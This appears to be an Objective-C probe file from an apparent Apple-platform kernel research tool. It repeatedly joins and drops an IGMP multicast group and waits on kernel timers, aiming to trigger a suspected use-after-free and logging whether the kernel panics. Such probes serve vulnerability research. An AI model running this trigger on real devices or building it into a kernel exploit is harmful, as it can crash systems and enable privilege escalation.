#import <Foundation/Foundation.h>
#import <sys/socket.h>
#import <netinet/in.h>
#import <arpa/inet.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import "ProbeLog.h"
#import "Probes.h"

void ProbeIGMP_Open(void) {
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) {
        [[ProbeLog shared] log:@"IGMP: socket failed errno=%d", errno];
        return;
    }
    [[ProbeLog shared] log:@"IGMP: socket ok fd=%d", fd];
    close(fd);
}

void ProbeIGMP_UAF(void) {
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) {
        [[ProbeLog shared] log:@"IGMP UAF: socket failed errno=%d", errno];
        return;
    }

    struct ip_mreq mreq;
    memset(&mreq, 0, sizeof(mreq));
    mreq.imr_multiaddr.s_addr = inet_addr("239.1.1.1");
    mreq.imr_interface.s_addr = htonl(INADDR_ANY);

    [[ProbeLog shared] log:@"IGMP UAF: start (join/drop 8 cycles)"];

    for (int i = 0; i < 8; i++) {
        int r1 = setsockopt(fd, IPPROTO_IP, IP_ADD_MEMBERSHIP, &mreq, sizeof(mreq));
        [[ProbeLog shared] log:@"IGMP UAF: cycle %d add=%d errno=%d", i, r1, errno];
        usleep(200 * 1000);

        int r2 = setsockopt(fd, IPPROTO_IP, IP_DROP_MEMBERSHIP, &mreq, sizeof(mreq));
        [[ProbeLog shared] log:@"IGMP UAF: cycle %d drop=%d errno=%d", i, r2, errno];

        // Let the IGMP timer / deferred task fire.
        usleep(1500 * 1000);
    }

    close(fd);
    [[ProbeLog shared] log:@"IGMP UAF: finished 8 cycles without panic"];
}
